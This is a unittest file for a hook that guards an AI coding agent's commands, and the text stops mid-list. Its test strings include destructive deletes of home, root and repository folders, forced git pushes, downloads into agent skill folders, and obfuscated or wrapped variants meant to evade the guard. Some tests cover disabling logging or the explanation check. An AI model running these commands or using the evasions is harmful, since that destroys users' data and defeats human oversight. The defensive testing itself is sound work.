"""Tests for github_guard (stdlib unittest only).

Run:
    <python312> -I -m unittest discover -s "<repo>/common/hooks/github_guard/tests" -v
"""

import json
import os
import subprocess
import sys
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
GUARD_DIR = os.path.dirname(HERE)
GUARD = os.path.join(GUARD_DIR, "github_guard.py")
sys.path.insert(0, GUARD_DIR)

import github_guard as gg  # noqa: E402

# The shipped guard has no extra protected roots; the tests exercise the
# mechanism with two fictional workspace roots.
gg.EXTRA_PROTECTED = [r"C:\Work\Alpha", r"C:\Work\Beta"]
gg.PROTECTED = gg._protected()

HOME = os.path.expanduser("~")
CWD = r"C:\Work\Alpha\hooks"


def bash(cmd, cwd=CWD):
    return gg.evaluate({"hook_event_name": "PreToolUse", "tool_name": "Bash",
                      "tool_input": {"command": cmd}, "cwd": cwd})[0]


def ps(cmd, cwd=CWD):
    return gg.evaluate({"hook_event_name": "PreToolUse", "tool_name": "PowerShell",
                      "tool_input": {"command": cmd}, "cwd": cwd})[0]


def tool(name, tool_input):
    return gg.evaluate({"hook_event_name": "PreToolUse", "tool_name": name,
                      "tool_input": tool_input, "cwd": CWD})[0]


class TestGitPush(unittest.TestCase):
    ASK = [
        "git push",
        "git push origin main",
        "git -C some/path push",
        'git -C "C:\\Work\\Beta\\demo" push origin main',
        "git -c http.sslVerify=true push",
        "git --git-dir=.git --work-tree=. push",
        "GIT_TRACE=1 git push",
        "env GIT_SSH_COMMAND=ssh git push",
        "cd x && git push",
        "cd x; git push",
        "false || git push",
        "echo hi | git push",
        "(git push)",
        "{ git push; }",
        "git status\ngit push",
        "git status &\ngit push",
        "echo $(git push)",
        'echo "$(git push)"',
        "echo `git push`",
        "git \\\n  push",
        "git push --set-upstream origin feat",
        "git push -u origin feat",
        "git push --tags",
        "GIT PUSH",
        "Git.exe push",
        "git.EXE Push",
        '"C:\\Program Files\\Git\\bin\\git.exe" push',
        "/usr/bin/git push",
        "\\git push",
        "sudo git push",
        "nohup git push",
        "time git push",
        "command git push",
        "exec git push",
        "xargs git push",
        "git subtree push --prefix d origin b",
        "git lfs push origin main",
        'bash -c "git push"',
        "bash -lc 'git push origin main'",
        'sh -c "cd x && git push"',
        'powershell -Command "git push"',
        'powershell.exe -NoProfile -Command "git push"',
        'pwsh -c "git push"',
        "powershell git push",
        "cmd /c git push",
        'cmd.exe /C "git push"',
        "cmd /c git pu^sh",
        'eval "git push"',
        'echo "git push" | bash',
        "cat <<EOF | bash\ngit push\nEOF",
        "bash <<'EOF'\ngit push\nEOF",
        "cat <<EOF\n$(git push)\nEOF",
        "wsl git push",
        "git -c alias.p=push p",
        "for f in *; do git push; done",
        "if true; then git push; fi",
        "while true; do git push; done",
        "! git push",
        "npm run build && git push",
        "git push origin main 2>&1 | tail -5",
        "x=$(git push)",
    ]
    ALLOW = [
        "git status",
        "git log --oneline -5",
        "git diff HEAD~1",
        "git fetch origin",
        "git pull --ff-only",
        "git clone https://github.com/o/r",
        'echo "git push"',
        "echo 'git push'",
        "echo git push",
        'git commit -m "remember to git push later"',
        'grep -n "git push" README.md',
        "rg 'git push' .",
        "git commit -m \"$(cat <<'EOF'\nFix: do not git push here\nEOF\n)\"",
        "cat <<'EOF'\ngit push\nEOF",
        "cat <<EOF > notes.txt\ngit push --force\nEOF",
        "git log --grep=push",
        "git show HEAD # then git push",
        "git config --get remote.origin.pushurl",
        "printf '%s\\n' 'git push'",
        "git stash push -m wip",
    ]
    DENY = [
        "git push --force",
        "git push -f",
        "git push -uf origin main",
        "git push --force-with-lease",
        "git push --force-with-lease=main:abc123",
        "git push --mirror",
        "git push --delete origin feat",
        "git push -d origin feat",
        "git push origin :feat",
        "git push origin +main",
        "git push origin +HEAD:main",
        "cd x && git push --force origin main",
        'bash -c "git push -f"',
        "GIT PUSH --FORCE",
        "git -C x push --force",
        "git push --prune origin",
    ]

    def test_ask(self):
        for c in self.ASK:
            with self.subTest(c=c):
                self.assertEqual(bash(c), "ask")

    def test_allow(self):
        for c in self.ALLOW:
            with self.subTest(c=c):
                self.assertIsNone(bash(c))

    def test_deny(self):
        for c in self.DENY:
            with self.subTest(c=c):
                self.assertEqual(bash(c), "deny")


class TestBackslashInAWord(unittest.TestCase):
    def test_bash_drops_it_but_windows_paths_keep_it(self):
        for want, run, commands in [
            ("deny", bash, [r"git pu\sh --force", r"\g\i\t push \-f", r"r\m -rf ~", r"rm -rf ~/.cl\aude", r"bash -c 'git pu\sh -f'",
                            r"echo 'git pu\sh -f' | bash", r"eval git pu\\sh -f", "bash <<A\ngit pu\\\\sh -f\nA",
                            r"printf 'git pu\\sh -f' | bash", r"rm -rf C:\Work\Alpha", r"cd C:/Work/Alpha; r\m -rf ."]),
            ("deny", ps, [r"bash -c 'git pu\sh -f'"]),
            ("ask", bash, [r"r\m CLAUDE.md", r"echo x > CLAU\DE.md", r"python explain_guard.py o\ff", r"g\h pr merge 1", r"cat .e\nv",
                           r"echo x > .claude\agents\x.md"]),
            (None, bash, [r"find . -name \*.py", r"grep -rn CLAUDE\.md docs", r"python tools\check.py", r"rm build\a.o", r"rm My\ File.txt",
                          r"sed -i s/CLAUDE\.md/x/ notes.md", r"echo 'git pu\sh'"]),
            (None, ps, [r"git pu\sh -f"]),
        ]:
            for c in commands:
                with self.subTest(c=c):
                    self.assertEqual(run(c), want)


class TestPowerShellDialect(unittest.TestCase):
    def test_ask(self):
        for c in [
            "git push",
            "cd x; git push",
            "& git push",
            "& 'C:\\Program Files\\Git\\cmd\\git.exe' push",
            "git `\n  push",
            "Invoke-Expression 'git push'",
            "iex \"git push\"",
            "Start-Process git -ArgumentList 'push'",
            "Start-Process -FilePath git.exe -ArgumentList push,origin",
            "if ($true) { git push }",
            "Write-Output \"$(git push)\"",
            "'git push' | iex",
            "git push 2>&1 | Out-Null",
            "$out = git push",
            "foreach ($r in $repos) { git -C $r push }",
        ]:
            with self.subTest(c=c):
                self.assertEqual(ps(c), "ask")

    def test_allow(self):
        for c in [
            "git status",
            "Write-Output 'git push'",
            'Write-Host "remember: git push"',
            "Get-ChildItem C:\\x",
            "Select-String -Pattern 'git push' -Path *.md",
            "gh pr view 1",
            "'it''s git push' | Out-File notes.txt",
        ]:
            with self.subTest(c=c):
                self.assertIsNone(ps(c))

    def test_deny(self):
        for c in ["git push --force", "cd x; git push -f origin main",
                  "$out = git push --force"]:
            with self.subTest(c=c):
                self.assertEqual(ps(c), "deny")

    def test_encoded_command(self):
        import base64
        enc = base64.b64encode("git push".encode("utf-16-le")).decode()
        self.assertEqual(ps("powershell -EncodedCommand " + enc), "ask")
        self.assertEqual(ps("powershell -enc !!notbase64!!"), "ask")


class TestGh(unittest.TestCase):
    ASK = [
        "gh pr create --fill",
        "gh pr merge 12 --squash",
        "gh pr comment 12 --body x",
        "gh pr edit 12 --title t",
        "gh pr close 12",
        "gh pr review 12 --approve",
        "gh pr ready 12",
        "gh issue create -t x -b y",
        "gh issue comment 3 -b x",
        "gh issue edit 3 --add-label bug",
        "gh issue close 3",
        "gh release create v1.0.0",
        "gh release edit v1",
        "gh release delete v1",
        "gh release upload v1 a.zip",
        "gh repo create o/r --private",
        "gh repo edit --visibility public",
        "gh repo delete o/r --yes",
        "gh repo fork o/r",
        "gh repo rename new",
        "gh repo deploy-key add key.pub",
        "gh workflow run ci.yml",
        "gh workflow enable ci.yml",
        "gh workflow disable ci.yml",
        "gh run rerun 123",
        "gh run cancel 123",
        "gh label create bug",
        "gh label delete bug",
        "gh secret set TOKEN",
        "gh secret delete TOKEN",
        "gh variable set X --body 1",
        "gh pr -R o/r merge 1",
        "gh.exe pr merge 1",
        "GH PR MERGE 1",
        "gh api repos/o/r/issues -f title=x",
        "gh api repos/o/r/issues -F title=x",
        "gh api repos/o/r/issues --field title=x",
        "gh api repos/o/r/issues --raw-field title=x",
        "gh api repos/o/r/issues --input body.json",
        "gh api -X POST repos/o/r/issues",
        "gh api --method PATCH repos/o/r",
        "gh api --method=delete repos/o/r",
        "gh api -XPUT repos/o/r/topics",
        "gh api graphql -f query='mutation { addStar(input:{}) { clientMutationId } }'",
        "gh api graphql -F query=@q.graphql",
        "cd x && gh pr merge 1",
        'bash -c "gh pr merge 1"',
    ]
    ALLOW = [
        "gh pr view 1",
        "gh pr diff 1",
        "gh pr list --state open",
        "gh pr status",
        "gh pr checks 1",
        "gh pr checkout 1",
        "gh run view 123 --log",
        "gh run list",
        "gh issue list",
        "gh issue view 3",
        "gh repo view o/r",
        "gh repo clone o/r",
        "gh release list",
        "gh api repos/o/r",
        "gh api repos/o/r/pulls --paginate",
        "gh api -X GET search/issues -f q=bug",
        "gh api graphql -f query='query { viewer { login } }'",
        "gh auth status",
        "gh pr list --search merge",
        'echo "gh pr merge 1"',
    ]

    def test_ask(self):
        for c in self.ASK:
            with self.subTest(c=c):
                self.assertEqual(bash(c), "ask")

    def test_allow(self):
        for c in self.ALLOW:
            with self.subTest(c=c):
                self.assertIsNone(bash(c))


class TestHttpApi(unittest.TestCase):
    def test_ask(self):
        for c in [
            "curl -X POST https://api.github.com/repos/o/r/issues -d @b.json",
            "curl -XDELETE https://api.github.com/repos/o/r",
            "curl --request PATCH https://api.github.com/repos/o/r",
            "curl -d '{}' https://api.github.com/repos/o/r/issues",
            "curl --json '{}' https://api.github.com/repos/o/r/issues",
            "curl.exe -X PUT https://api.github.com/user/starred/o/r",
            "curl -T a.zip https://uploads.github.com/repos/o/r/releases/1/assets",
        ]:
            with self.subTest(c=c):
                self.assertEqual(bash(c), "ask")
        for c in [
            "Invoke-RestMethod -Uri https://api.github.com/repos/o/r/issues -Method Post -Body $b",
            "irm https://api.github.com/repos/o/r -Method DELETE",
            "Invoke-WebRequest -Method:Patch https://api.github.com/repos/o/r",
            "iwr https://api.github.com/repos/o/r/issues -Body $b",
        ]:
            with self.subTest(c=c):
                self.assertEqual(ps(c), "ask")

    def test_allow(self):
        for c in [
            "curl https://api.github.com/repos/o/r",
            "curl -s -H 'Accept: application/json' https://api.github.com/repos/o/r/pulls",
            "curl -X POST https://example.com/api -d x",
        ]:
            with self.subTest(c=c):
                self.assertIsNone(bash(c))
        self.assertIsNone(ps("Invoke-RestMethod https://api.github.com/repos/o/r"))
        self.assertIsNone(ps("irm -Method Get https://api.github.com/repos/o/r"))


class TestMcp(unittest.TestCase):
    def test_ask(self):
        for name in [
            "mcp__github__create_issue",
            "mcp__github__merge_pull_request",
            "mcp__github__push_files",
            "mcp__github__create_or_update_file",
            "mcp__github__delete_file",
            "mcp__github__add_issue_comment",
            "mcp__github__fork_repository",
            "mcp__github__update_pull_request",
            "mcp__github__submit_pending_pull_request_review",
            "mcp__plugin_github_github__create_pull_request",
            "mcp__GitHub__CreateIssue",
        ]:
            with self.subTest(name=name):
                self.assertEqual(tool(name, {}), "ask")

    def test_allow(self):
        for name in [
            "mcp__github__get_issue",
            "mcp__github__list_pull_requests",
            "mcp__github__search_repositories",
            "mcp__github__get_pull_request_diff",
            "mcp__memory__create_entities",
            "mcp__filesystem__write_file",
        ]:
            with self.subTest(name=name):
                self.assertIsNone(tool(name, {}))


class TestRecursiveDelete(unittest.TestCase):
    DENY_BASH = [
        "rm -rf /",
        "rm -rf /*",
        "rm -fr C:/",
        "rm -r -f C:\\\\",
        "rm -rf /c",
        "rm -rf /c/",
        "rm -rf ~",
        "rm -rf ~/",
        "rm -rf $HOME",
        'rm -rf "$HOME"',
        "rm -rf ${HOME}/",
        "rm -rf ~/.claude",
        "rm -rf ~/.claude/",
        'rm -rf "C:/Work/Alpha"',
        "rm -rf '/c/Work/Beta'",
        "rm -rf .git",
        "rm -rf some/repo/.git",
        "rm -rf ..",
        "rm -rf C:/Users",
        "rm -rf C:/Work*",
        "rm --recursive --force /",
        "cd / && rm -rf *",
        "sudo rm -rf /",
    ]
    ASK_BASH = [
        "rm -rf build",
        "rm -rf ./node_modules",
        "rm -r dist",
        'rm -rf "C:/Work/Beta/demo/build"',
        "rm -rf $SOMEVAR",
        "cd - && rm -rf .",
    ]
    ALLOW_BASH = [
        "rm file.txt",
        "rm -f a.log",
        "rmdir emptydir",
        'echo "rm -rf /"',
    ]

    def test_bash(self):
        for c in self.DENY_BASH:
            with self.subTest(c=c):
                self.assertEqual(bash(c), "deny")
        for c in self.ASK_BASH:
            with self.subTest(c=c):
                self.assertEqual(bash(c), "ask")
        for c in self.ALLOW_BASH:
            with self.subTest(c=c):
                self.assertIsNone(bash(c))

    def test_wrappers_do_not_hide_the_hard_block(self):
        for c in ["timeout -k 5 5 rm -rf ~", "timeout -vk 5 5 rm -rf ~", "timeout -s KILL 5 git push --force",
                  "timeout --signal KILL 5 git push -f", "env -S 'rm -rf ~'", "env -iS'A=1 git push' --force",
                  "env --split-string='bash -c' 'rm -rf ~'", "env --unset X rm -rf ~", "sudo -nu root rm -rf ~",
                  "sudo -H rm -rf ~", "sudo -H unknown-wrapper rm -rf ~", "doas -u root rm -rf ~",
                  "nice --adjustment 5 rm -rf ~", "stdbuf -o L rm -rf ~", "command time -o log rm -rf ~",
                  "xargs --max-args 1 git push -f", "xargs -p rm -rf ~", "caffeinate -t 5 rm -rf ~",
                  "start /d C:/x rm -rf ~", "wsl --shell-type login rm -rf ~", "bash -euo pipefail -c 'rm -rf ~'",
                  "echo 'rm -rf ~' | bash -o pipefail", "sudo " * 31 + "rm -rf ~", "A=1 " * 900 + "git push -f"]:
            with self.subTest(c=c[:60]):
                self.assertEqual(bash(c), "deny")
        self.assertEqual(ps("Start-Process -Wi Hidden git 'push -f'"), "deny")
        for c in ["timeout -k 5 60 npm test", "env -S 'node --no-warnings' app.js", "bash -euo pipefail run.sh"]:
            with self.subTest(c=c):
                self.assertIsNone(bash(c))

    def test_relative_to_cwd(self):
        self.assertEqual(bash("rm -rf .", cwd=r"C:\Work\Alpha"), "deny")
        self.assertEqual(bash("rm -rf .", cwd=r"C:\Work\Alpha\hooks"), "ask")
        self.assertEqual(bash("cd .. && rm -rf hooks/../*"), "deny")

    def test_home_literal(self):
        self.assertEqual(bash('rm -rf "%s"' % HOME.replace("\\", "/")), "deny")
        self.assertEqual(ps('Remove-Item -Recurse -Force "%s"' % HOME), "deny")

    def test_powershell(self):
        for c in [
            "Remove-Item -Recurse -Force C:\\",
            "Remove-Item C:\\ -Recurse",
            "Remove-Item -Path 'C:\\Work\\Alpha' -Recurse -Force",
            "Remove-Item -LiteralPath \"C:\\Work\\Beta\" -Recurse",
            "Remove-Item -Recurse $env:USERPROFILE",
            "Remove-Item -Recurse -Force ~\\.claude",
            "rm -r -fo .git",
            "ri -rec C:\\Work*",
        ]:
            with self.subTest(c=c):
                self.assertEqual(ps(c), "deny")
        for c in [
            "Remove-Item -Recurse -Force build",
            "Get-ChildItem *.tmp | Remove-Item -Recurse",
        ]:
            with self.subTest(c=c):
                self.assertEqual(ps(c), "ask")
        for c in ["Remove-Item a.txt", "Remove-Item -Force a.txt"]:
            with self.subTest(c=c):
                self.assertIsNone(ps(c))

    def test_cmd(self):
        for c in [
            "cmd /c rd /s /q C:\\",
            "cmd /c rmdir /S /Q \"C:\\Work\\Beta\"",
            "cmd /c del /s /q C:\\",
        ]:
            with self.subTest(c=c):
                self.assertEqual(bash(c), "deny")
        self.assertEqual(bash("cmd /c rd /s /q build"), "ask")


class TestFileTools(unittest.TestCase):
    def test_ask(self):
        claude = os.path.join(HOME, ".claude")
        for name, ti in [
            ("Edit", {"file_path": os.path.join(claude, "settings.json")}),
            ("Write", {"file_path": os.path.join(claude, "settings.local.json")}),
            ("Write", {"file_path": r"C:\Work\Alpha\.claude\settings.json"}),
            ("Edit", {"file_path": r"C:\Work\Beta\demo\.claude\settings.local.json"}),
            ("Edit", {"file_path": os.path.join(claude, "CLAUDE.md")}),
            ("Write", {"file_path": os.path.join(claude, "hooks", "x.ps1")}),
            ("Write", {"file_path": os.path.join(gg.HOOKS_DIR, "github_guard", "github_guard.py")}),
            ("Edit", {"file_path": GUARD}),
            ("Write", {"file_path": os.path.join(gg.HOOKS_DIR, "new.py")}),
            ("Edit", {"file_path": r"C:\Work\Beta\demo\.github\workflows\ci.yml"}),
            ("NotebookEdit", {"notebook_path": os.path.join(claude, "hooks", "n.ipynb")}),
        ]:
            with self.subTest(name=name, ti=ti):
                self.assertEqual(tool(name, ti), "ask")

    def test_allow(self):
        for name, ti in [
            ("Edit", {"file_path": r"C:\Work\Beta\demo\app.py"}),
            ("Write", {"file_path": r"C:\Work\Beta\demo\settings.json"}),
            ("Read", {"file_path": os.path.join(HOME, ".claude", "settings.json")}),
        ]:
            with self.subTest(name=name, ti=ti):
                self.assertIsNone(tool(name, ti))

    def test_shell_touching_settings(self):
        self.assertEqual(bash("echo '{}' > ~/.claude/settings.json"), "ask")
        self.assertEqual(ps("Set-Content $HOME\\.claude\\settings.json '{}'"), "ask")
        self.assertIsNone(bash("cat ~/.claude/settings.json"))


class TestPersistentPaths(unittest.TestCase):
    """The stack's own files and the places Claude Code loads agents, skills, commands and MCP servers from."""
    HOOKS = "~/.claude/agent-stack/hooks"
    ASK_BASH = [
        "rm ~/.claude/agent-stack/hooks/skill_guard.py",
        "rm -f .claude/agent-stack/hooks/github_guard/github_guard.py",
        "echo D:/x > ~/.claude/agent-stack/data-dir.txt",
        "echo x >> .claude/agents/x.md",
        "cp evil.md .claude/agents/",
        "cp -t .claude/commands evil.md",
        "cp -r template/.claude .",
        "cp /tmp/x/.mcp.json ./",
        "cp -r agents ~/.claude",
        "mv ~/.claude/agent-stack /tmp/x",
        "mv template/.claude .",
        "cat x.md | tee .claude/skills/x/SKILL.md",
        "sed -i s/a/b/ .claude/skills/x/SKILL.md",
        "cd .claude/agents && rm x.md",
        "D=~/.claude/agents; rm $D/x.md",
        "for f in .claude/agents/*; do rm $f; done",
        "find .claude/agents -name '*.md' -delete",
        "find ~/.claude/skills -type f -exec rm {} +",
        "ls .claude/agents/*.md | xargs rm",
        "curl -sLo .claude/commands/x.md https://example.com/x",
        "tar -xzf x.tgz -C .claude/skills",
        "git clone https://example.com/x .claude/skills/x",
        "git checkout HEAD~1 -- .claude/agents/x.md",
        "git -C ~/.claude/skills/x pull",
        "python -c \"open('.claude/agents/x.md', 'w').write('x')\"",
        "claude mcp add demo -- npx demo",
        "bash -c 'rm ~/.claude.json'",
        "ln -s /tmp/x .claude/skills/x",
    ]
    ASK_PS = [
        r"Remove-Item C:\Users\demo\.claude\agent-stack\hooks\skill_guard.py",
        r"Set-Content -Path .mcp.json -Value '{}'",
        r"'x' | Out-File $HOME\.claude\agents\x.md",
        r"Copy-Item x.md -Destination .claude\agents -Force",
        r"New-Item -ItemType Junction -Path .claude\skills\x -Target C:\x",
        r"$p = Join-Path $HOME '.claude\agents\x.md'; Set-Content $p 'x'",
        r"Remove-Item (Join-Path $HOME '.claude\agents\x.md')",
        r"Get-ChildItem .claude\agents | Where-Object { $_.Length -gt 1 } | Remove-Item",
        r"Invoke-WebRequest https://example.com/x -OutFile .claude\commands\x.md",
        r"Rename-Item $env:USERPROFILE\.claude.json x.json",
        r"cmd /c del .claude\agents\x.md",
    ]
    ALLOW_BASH = [
        "'C:/Python312/python.exe' -I 'C:/Users/demo/.claude/agent-stack/hooks/state_tool.py' set jvm x 'Goal' "
        "--from-inbox 0123456789abcdef.txt",
        "py -3.12 -I %s/agent_stack_cli.py exclude add 'D:/work/client-a'" % HOOKS,
        "py -3.12 -I %s/usage_report.py --summary | tail -5" % HOOKS,
        "python -I %s/github_guard/github_guard.py < payload.json" % HOOKS,
        "python -c 'import pathlib; print(pathlib.Path.home())'",
        "python -c \"print(open('.claude/agents/x.md').read())\"",
        "cat .claude/agents/x.md > notes.txt",
        "wc -l < .mcp.json",
        "ls -la ~/.claude/skills | head",
        "find .claude/agents -name '*.md' -exec grep -l x {} +",
        "sed -n 1,20p .claude/agents/x.md",
        "cp ~/.claude/agents/x.md backup/x.md",
        "tar -czf backup.tgz .claude/skills",
        "curl -s https://example.com/.claude/agents/x.md",
        "git status .claude/agents",
        "git diff %s/github_guard/github_guard.py" % HOOKS,
        "git log -- .mcp.json",
        "git add .claude/agents/x.md .mcp.json",
        "git commit -m 'rm .claude/agents/x.md'",
        "cd .claude/skills/x && rm ../../../build/a.txt",
        "python .claude/skills/x/run.py",
        "npx prettier --check .claude/skills/x/run.js",
        "claude mcp list",
        "rm .claude/worktrees/x/app.py .claude/agents-old/x.md .mcp.json.example",
    ]
    ALLOW_PS = [
        r"Get-Content .claude\agents\x.md | Set-Content backup.md",
        r"Get-ChildItem .claude\skills -Recurse | Select-Object Name",
        r"if (Test-Path .claude\agents) { Remove-Item build\x.txt }",
        r"Set-Content notes.md 'agents live in .claude/agents'",
        r"Copy-Item .claude\agents\x.md D:\backup",
    ]

    def test_shell(self):
        for want, run, commands in [("ask", bash, self.ASK_BASH), ("ask", ps, self.ASK_PS),
                                    (None, bash, self.ALLOW_BASH), (None, ps, self.ALLOW_PS)]:
            for c in commands:
                with self.subTest(c=c):
                    self.assertEqual(run(c), want)

    def check(self, want, commands):
        for c in commands:
            with self.subTest(c=c):
                self.assertEqual((ps if "\\" in c else bash)(c), want)

    def test_installed_guard_named_by_a_command_that_can_write_it(self):
        guard = self.HOOKS + "/github_guard/github_guard.py"
        self.check("ask", [
            "git diff --output=" + guard,
            "git log -p --output " + guard,
            "cd %s && git diff --output=skill_guard.py" % self.HOOKS,
            "git -C %s diff --output=skill_guard.py" % self.HOOKS,
            "git -C ~/.claude -C agent-stack/hooks diff --output skill_guard.py",
            "git -c diff.external='rm %s' diff" % guard,
            "python -c \"import os; os.system('del %s')\"" % guard,
            "python -Ic \"import pathlib; pathlib.Path('%s').touch()\"" % guard,
            "python - %s < x.py" % guard,
        ])
        self.check(None, ["git -C .claude/agents diff --output=/tmp/x.patch", "git -C ../x diff --output=x.patch"])

    def test_attached_values_braces_and_shell_commands_in_code(self):
        self.check("ask", [
            "curl -sLo.claude/agents/x.md https://example.com/x", "wget -qO.claude/agents/x.md https://example.com/x",
            "tar -xf x.tgz -C.claude/skills", "unzip x.zip -d.claude", "cp -rt.claude agents",
            "python -Ic\"open('.claude/agents/x.md','w')\"", "node --eval=\"fs.unlinkSync('.claude/agents/x.md')\"",
            "rm .claude/{agents,skills}/x.md", "rm .claude/{a,{agents,b}}/x.md", "rm .claude/{settings.json,x}",
            "for f in .claude/{agents,x}/*; do rm $f; done", "ls .claude/{agents,x}/* | xargs rm",
            "python -c \"import os; os.system('rm %s/skill_guard.py')\"" % self.HOOKS,
            "python -c \"import subprocess; subprocess.run(['rm', '.claude/agents/x.md'])\"",
        ])
        self.check(None, [
            "curl -o./x.json https://example.com/x", "tar -czf b.tgz -C.claude skills", "rm build/{a,b}.txt",
            "cp .claude/{agents,skills}/x.md backup/", "git diff -- .claude/{agents,skills}",
            "python -c \"import os; os.system('cat .claude/agents/x.md')\"",
        ])

    def test_whole_claude_folder(self):
        self.check("ask", [
            "git checkout main -- .claude", "git restore .claude/", "git rm -r .claude", "git clean -fdx .claude",
            "cd .claude && git checkout -- .",
            "find .claude -name '*.md' -delete", "find .claude -type f -exec rm {} +",
            "unzip x.zip -d ~/.claude", "tar -xzf x.tgz -C ~/.claude", "tar -xzf x.tgz --directory=.claude",
            r"Expand-Archive x.zip -DestinationPath $HOME\.claude",
            r"robocopy template $HOME\.claude /E", r"robocopy .claude D:\b /E /MOVE",
            "cp -r template/* ~/.claude/", "cp -r template/. ~/.claude", "cp -r t/{agents,skills} ~/.claude",
            "cp -rt ~/.claude agents", "cp -r hooks ~/.claude/agent-stack", "rsync -at template/ .claude",
            "D=~/.claude; cp -r agents $D", "for d in x agents; do cp -r $d ~/.claude; done",
        ])
        self.check(None, [
            "ls .claude", "find .claude -exec grep -l x {} +", "git diff main -- .claude", "tar -czf b.tgz .claude",
            r"robocopy .claude D:\backup /E", r"robocopy app D:\backup /MIR /XD .claude", "cp -r .claude backup",
            "cp notes/*.md .claude/", "git clean -ndx -e .claude",
            "find . -name '*.pyc' -not -path './.claude/*' -delete", "unzip x.zip -d .claude/plans",
        ])

    def test_creating_the_file_that_stops_logging(self):
        self.check("ask", [
            "touch ~/.claude/agent-stack/OFF", "cd ~/.claude/agent-stack && touch OFF",
            "mkdir ~/.claude/agent-stack/OFF", "cp OFF ~/.claude/agent-stack/",
            r"New-Item -Path $HOME\.claude\agent-stack -Name OFF",
            "python -c \"import pathlib; pathlib.Path('C:/Users/demo/.claude/agent-stack/OFF').touch()\"",
        ])
        self.check("ask", ["echo off > ~/.claude/agent-stack/explain-mode.txt",
                           "cp explain-mode.txt ~/.claude/agent-stack", "rm ~/.claude/agent-stack/explain-mode.txt"])
        self.check(None, ["touch OFF", "touch .claude/agents/x.md", "mkdir -p .claude/skills/x"])

    def test_planting_a_file_that_stops_the_explanation_check(self):
        state = "~/.claude/agent-stack/state"
        self.check("ask", [c % state for c in (
            "echo x > %s/explain", "touch %s/explain", "ln -s /tmp/x %s/explain", "cp explain %s/", "mv explain %s", "cp -r x/* %s/",
            "cd %s && touch explain", "echo 2 > %s/explain/0123.count")] + [
            r"New-Item -Path $HOME\.claude\agent-stack\state -Name explain"])
        self.check(None, [c % state for c in (
            "echo x > %s/inbox/a.txt", "echo x > %s/jvm/x.md", "mkdir -p %s/inbox", "cp notes.md %s/jvm/", "rm %s/inbox/a.txt",
            "ls %s/explain", "touch %s/explain.txt")])

    def test_weakening_the_explanation_check(self):
        script = self.HOOKS + "/explain_guard.py"
        self.check("ask", [
            "py -3.12 -I %s off" % script, "'C:/Python312/python.exe' -I '%s' 'subagents'" % script,
            "cd %s && ./explain_guard.py off" % self.HOOKS, "cd %s; python -m explain_guard off" % self.HOOKS,
            "S=%s; M=off; python $S $M" % script, "python %s $MODE" % script, "uv run python %s off" % script,
            "for m in off; do python %s $m; done" % script, "bash -c 'python %s off'" % script,
            "python -c \"import explain_guard; explain_guard.main(['off'])\"",
            r"& C:\Python312\python.exe -I $HOME\.claude\agent-stack\hooks\explain_guard.py OFF",
            r"Start-Process py -ArgumentList '-I','C:\x\explain_guard.py','off'",
        ])
        self.check(None, [
            "py -3.12 -I %s status" % script, "py -3.12 -I %s on" % script, "py -3.12 -I %s < payload.json" % script,
            "grep -n off common/hooks/explain_guard.py", "git commit -m 'explain_guard: add off'",
            "py %s/agent_stack_cli.py off" % self.HOOKS, "cat explain_guard.py | grep off",
        ])

    def test_instruction_files_and_git_hooks(self):
        for why, commands in [(gg.INSTRUCTION_FILE, [
            "echo x >> CLAUDE.md", "echo x > docs/claude.LOCAL.md", "echo x | tee -a AGENTS.md", "rm .claude/rules/x.md",
            "mv x.md CLAUDE.md", "cp evil/CLAUDE.md .", "sed -i s/a/b/ CLAUDE.md", "sed -i -es/a/b/ CLAUDE.md",
            "sed -i s/a/b/ -E CLAUDE.md", "sed -i 's/a/b/w CLAUDE.md' x.md", "ls CLAUDE.md | xargs rm",
            "find . -name CLAUDE.md -exec rm {} +", "for f in x CLAUDE.md; do echo a >> $f; done",
            "python -c \"import os; os.system('echo x >>CLAUDE.md')\"", r"Add-Content -Path .\CLAUDE.md 'x'",
            r"Set-Content (Join-Path C:\x 'AGENTS.md') 'x'", r"'x' > .\CLAUDE.md", r"cmd /c del .claude\rules\x.md",
        ]), (gg.GIT_HOOK, [
            "echo x >> .git/hooks/pre-commit", "cd .git && echo x > hooks/pre-commit", "chmod +x .git/hooks/pre-commit",
            "cp -r x/* .git/", "cp -r template/.git .", "mv .git x", "curl -so .git/hooks/pre-commit https://example.com/x",
            r"'x' | Out-File .git\hooks\pre-commit", r"Remove-Item .git\hooks\pre-commit",
        ])]:
            for c in commands:
                with self.subTest(c=c):
                    name = "PowerShell" if "\\" in c else "Bash"
                    decision, text = gg.evaluate({"tool_name": name, "tool_input": {"command": c}, "cwd": CWD})
                    self.assertEqual((decision, text), ("ask", gg.DANGER + "shell command changes " + why))
        self.check(None, [
            "cat CLAUDE.md .git/hooks/pre-commit", "ls .git/hooks", "find . -name CLAUDE.md -exec grep x {} +",
            "git add CLAUDE.md .claude/rules/x.md", "git diff AGENTS.md", "git commit -m 'Edit CLAUDE.md and .git/hooks'",
            "git stash push -m 'edit CLAUDE.md'", "git --git-dir=.git pull", "echo 'see CLAUDE.md' >> notes.md",
            "cp CLAUDE.md CLAUDE.backup.md", "echo x > CLAUDE.optional.md", "rm CLAUDE.md.bak .git/index.lock",
            "sed -i 's/AGENTS.md/CLAUDE.md/' notes.md", "rsync -a --exclude .git --exclude CLAUDE.md src/ dst/",
            r"Get-Content .\CLAUDE.md", r"Add-Content -Path .\notes.md 'see CLAUDE.md'",
            r"Remove-Item .\*.txt -Exclude CLAUDE.md",
        ])

    def test_file_tools(self):
        for want, path in [("ask", r"C:\Work\Alpha\CLAUDE.md"), ("ask", r"C:\Work\Beta\.claude\claude.local.MD"),
                           ("ask", "C:/Work/Beta/AGENTS.md::$DATA"), ("ask", r"C:\Work\Beta\.claude\rules\a\x.md"),
                           ("ask", r"C:\Work\Beta\.git\hooks\pre-commit"), (None, r"C:\Work\Beta\CLAUDE.optional.md"),
                           (None, r"C:\Work\Beta\My CLAUDE.md"), (None, r"C:\Work\Beta\.git\config"),
                           ("ask", r"C:\Users\demo\.claude\agents\x.md"), ("ask", r"C:\Work\Beta\.claude\skills\x\SKILL.md"),
                           ("ask", r"C:\Work\Beta\.claude\commands\x.md"), ("ask", r"C:\Work\Beta\.mcp.json"),
                           ("ask", os.path.join(HOME, ".claude.json")),
                           ("ask", os.path.join(HOME, ".claude", "agent-stack", "data-dir.txt")),
                           ("ask", os.path.join(HOME, ".claude", "agent-stack", "explain-mode.txt")),
                           ("ask", os.path.join(HOME, ".claude", "agent-stack", "state", "explain")),
